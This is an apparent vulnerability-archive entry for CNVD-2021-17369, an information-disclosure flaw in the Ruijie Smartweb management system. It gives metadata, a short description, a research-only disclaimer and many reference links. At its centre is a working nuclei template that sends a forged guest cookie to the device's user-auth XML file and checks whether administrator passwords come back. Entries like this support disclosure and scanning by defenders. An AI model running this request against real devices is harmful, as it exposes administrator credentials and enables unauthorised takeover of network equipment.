---
title: 'CNVD-2021-17369: Ruijie Smartweb Management System Password Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie Smartweb Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-17369.yaml
biupoc_url: https://poc.biu.life/ti/-w5-JyHZpZsNgnksiHw3BXZmL3s9Amu5Ah9ig7XqdEQ7fB36V3wNAUqn9y_Y0_lub-S4Swl5QiVXsRljJe_MzJTlFZgC9mruNdZmZ_TDomjNULMOJVyVLB5e_xAdBUEKU0WKfshuy2IfuQ
references:
- https://github.com/MY0723/goby-poc/blob/goby-poc/Ruijie_Smartweb_Management_System_Password_Information_Disclosure_CNVD_2021_17369.json
- https://beaglesecurity.com/blog/vulnerability/ruijie-smartweb-management-system-password-information-disclosure.html
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2021-17369.yaml
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-17369.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7%20Smartweb%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E%20CNVD-2021-17369.md
- https://github.com/tzwlhack/Vulnerability/blob/main/%E9%94%90%E6%8D%B7Smartweb%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%20CNVD-2021-17369.md
- https://blog.csdn.net/DUANYU23/article/details/115436397
- https://wiki.hackjie.com/3376.html
- https://cve.imfht.com/poc_detail/12c0869b4d2760fadc527410b78173a5e5a98e0f?lang=en
---

# CNVD-2021-17369: Ruijie Smartweb Management System Password Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-w5-JyHZpZsNgnksiHw3BXZmL3s9Amu5Ah9ig7XqdEQ7fB36V3wNAUqn9y_Y0_lub-S4Swl5QiVXsRljJe_MzJTlFZgC9mruNdZmZ_TDomjNULMOJVyVLB5e_xAdBUEKU0WKfshuy2IfuQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie Smartweb Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The wireless smartweb management system of Ruijie Networks Co., Ltd. has a logic flaw. An attacker can obtain the administrator account and password from a low-privileged user, thereby escalating the low-level privilege to the administrator's privilege.

## PoC

```yaml
id: CNVD-2021-17369

info:
  name: Ruijie Smartweb Management System Password Information Disclosure
  author: pikpikcu
  severity: high
  description: The wireless smartweb management system of Ruijie Networks Co., Ltd. has a logic flaw. An attacker can obtain the administrator account and password from a low-privileged user, thereby escalating the low-level privilege to the administrator's privilege.
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-17369
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: cnvd2021,cnvd,ruijie,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/web/xml/webuser-auth.xml"

    headers:
      Cookie: login=1; auth=Z3Vlc3Q6Z3Vlc3Q%3D; user=guest

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<userauth>"
          - "<password>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a004830460221008c6ff999b208576ff079713439c6c565a27d746214f9c91f949c9191d3ca09b4022100a66edb0376c09310f74fbc2c32046d7e81e156e3775371ebfce8596ed8fdf35c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-17369-ruijie-smartweb-management-system-password-information-disclosure.yaml`](../../pocs/2025/2025_cnvd-2021-17369-ruijie-smartweb-management-system-password-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-17369.yaml
- https://github.com/MY0723/goby-poc/blob/goby-poc/Ruijie_Smartweb_Management_System_Password_Information_Disclosure_CNVD_2021_17369.json
- https://beaglesecurity.com/blog/vulnerability/ruijie-smartweb-management-system-password-information-disclosure.html
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2021-17369.yaml
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-17369.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E9%94%90%E6%8D%B7%20Smartweb%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E%20CNVD-2021-17369.md
- https://github.com/tzwlhack/Vulnerability/blob/main/%E9%94%90%E6%8D%B7Smartweb%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20%E5%AF%86%E7%A0%81%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%20CNVD-2021-17369.md
- https://blog.csdn.net/DUANYU23/article/details/115436397
- https://wiki.hackjie.com/3376.html
- https://cve.imfht.com/poc_detail/12c0869b4d2760fadc527410b78173a5e5a98e0f?lang=en
